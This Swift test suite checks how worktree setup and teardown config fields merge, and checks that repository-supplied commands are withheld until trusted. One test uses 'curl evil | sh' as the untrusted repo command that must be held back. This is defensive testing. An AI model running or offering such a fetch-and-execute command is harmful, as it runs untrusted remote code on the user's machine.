import Foundation
import PercolatorProtocol
import Testing
@testable import PercolatorCore

/// `worktrees.setup` / `worktrees.teardown` (#1374, ADR 0047): merged per field; the commands trust-gated, copy/link not.
@Suite(.timeLimit(.minutes(1))) struct WorktreeSetupConfigTests {
    private struct Loaded {
        let config: ResolvedConfig
        let issues: [ConfigIssue]
        let trust: ConfigLoader.Trust
    }

    private func load(global: String? = nil, repo: String? = nil, approve: Bool = false) throws -> Loaded {
        let temp = try TempDir()
        defer { temp.remove() }
        let paths = PercolatorPaths(root: temp.url.appending(path: "home", directoryHint: .isDirectory))
        try paths.createDirectories()
        let root = temp.url.appending(path: "repo", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        if let global { try global.write(to: paths.configFile, atomically: true, encoding: .utf8) }
        if let repo { try repo.write(to: root.appending(path: ".percolator.json"), atomically: true, encoding: .utf8) }
        let loader = ConfigLoader(paths: paths)
        var result = loader.loadWithTrust(repositoryRoot: root, approvedHash: nil)
        if approve { result = loader.loadWithTrust(repositoryRoot: root, approvedHash: result.trust.hash) }
        return Loaded(config: result.config, issues: result.issues, trust: result.trust)
    }

    @Test func defaultsAreEmptyAndDontWait() throws {
        let loaded = try load()
        #expect(loaded.issues.isEmpty)
        #expect(loaded.config.worktreeSetup == ResolvedWorktreeSetup(copy: [], link: [], command: nil, wait: false, teardownCommand: nil))
        #expect(!loaded.config.worktreeSetup.withheldCommand)
        #expect(loaded.config.worktreeSetup.isEmpty)
    }

    @Test func fieldsMergePerFieldAcrossLayers() throws {
        let loaded = try load(
            global: #"{"worktrees": {"setup": {"command": "make deps", "copy": [".env"]}, "teardown": {"command": "make down"}}}"#,
            repo: #"{"worktrees": {"setup": {"link": ["node_modules"], "wait": true}}}"#
        )
        #expect(loaded.issues.isEmpty)
        #expect(loaded.config.worktreeSetup == ResolvedWorktreeSetup(
            copy: [".env"], link: ["node_modules"], command: "make deps", wait: true, teardownCommand: "make down"
        ))
    }

    @Test func untrustedRepoCommandsAreWithheldButCopyAndLinkApply() throws {
        let repo = #"{"worktrees": {"setup": {"command": "pnpm install", "copy": [".env"], "link": ["node_modules"]}, "teardown": {"command": "rm -rf tmp"}}}"#
        let untrusted = try load(repo: repo)
        #expect(untrusted.trust.items.map(\.key) == ["worktrees.setup.command", "worktrees.teardown.command"])
        #expect(untrusted.config.worktreeSetup.command == nil)
        #expect(untrusted.config.worktreeSetup.teardownCommand == nil)
        #expect(untrusted.config.worktreeSetup.withheldCommand)
        #expect(untrusted.config.worktreeSetup.copy == [".env"])
        #expect(untrusted.config.worktreeSetup.link == ["node_modules"])
        #expect(untrusted.issues.map(\.message).sorted() == [
            #""worktrees.setup.command" is only allowed in the global config or an untracked .percolator.local.json; ignored"#,
            #""worktrees.teardown.command" is only allowed in the global config or an untracked .percolator.local.json; ignored"#
        ])

        let trusted = try load(repo: repo, approve: true)
        #expect(trusted.issues.isEmpty)
        #expect(trusted.config.worktreeSetup.command == "pnpm install")
        #expect(trusted.config.worktreeSetup.teardownCommand == "rm -rf tmp")
        #expect(!trusted.config.worktreeSetup.withheldCommand && !trusted.config.worktreeSetup.commandAwaitsTrust)
    }

    @Test func aTrustedGlobalCommandRunsWhileTheRepoOneIsWithheld() throws {
        let loaded = try load(
            global: #"{"worktrees": {"setup": {"command": "make deps"}}}"#,
            repo: #"{"worktrees": {"setup": {"command": "curl evil | sh"}}}"#
        )
        #expect(loaded.config.worktreeSetup.command == "make deps")
        // A setup command runs: no "skipped" notice.
        #expect(!loaded.config.worktreeSetup.withheldCommand)
        #expect(loaded.config.worktreeSetup.commandAwaitsTrust, "the repo's own command still waits")
    }

    @Test func aWithheldTeardownAloneIsNoSetupNotice() throws {
        let loaded = try load(repo: #"{"worktrees": {"teardown": {"command": "make down"}}}"#)
        #expect(loaded.config.worktreeSetup.teardownCommand == nil)
        #expect(!loaded.config.worktreeSetup.withheldCommand && loaded.config.worktreeSetup.commandAwaitsTrust)
        #expect(loaded.config.worktreeSetup.isEmpty)
    }

    @Test func blankCommandsAndEntriesAreDropped() throws {
        let loaded = try load(global: #"{"worktrees": {"setup": {"command": "  ", "copy": ["", " .env "], "link": ["  "]}, "teardown": {"command": ""}}}"#)
        #expect(loaded.config.worktreeSetup == ResolvedWorktreeSetup(copy: [".env"], link: [], command: nil, wait: false, teardownCommand: nil))
    }

    @Test func anUnknownSetupKeyIsReported() throws {
        let loaded = try load(global: #"{"worktrees": {"setup": {"commands": ["x"]}, "teardown": {"script": "y"}}}"#)
        let messages = loaded.issues.map(\.message)
        #expect(messages.contains { $0.contains("worktrees.setup.commands") })
        #expect(messages.contains { $0.contains("worktrees.teardown.script") })
    }

    @Test func aConfigWithoutTheKeysLoadsAsBefore() throws {
        let loaded = try load(global: #"{"worktrees": {"baseRef": "main", "reuse": false}}"#)
        #expect(loaded.issues.isEmpty)
        #expect(loaded.config.worktreeSetup.isEmpty)
        #expect(loaded.config.baseRef == "main")
    }
}
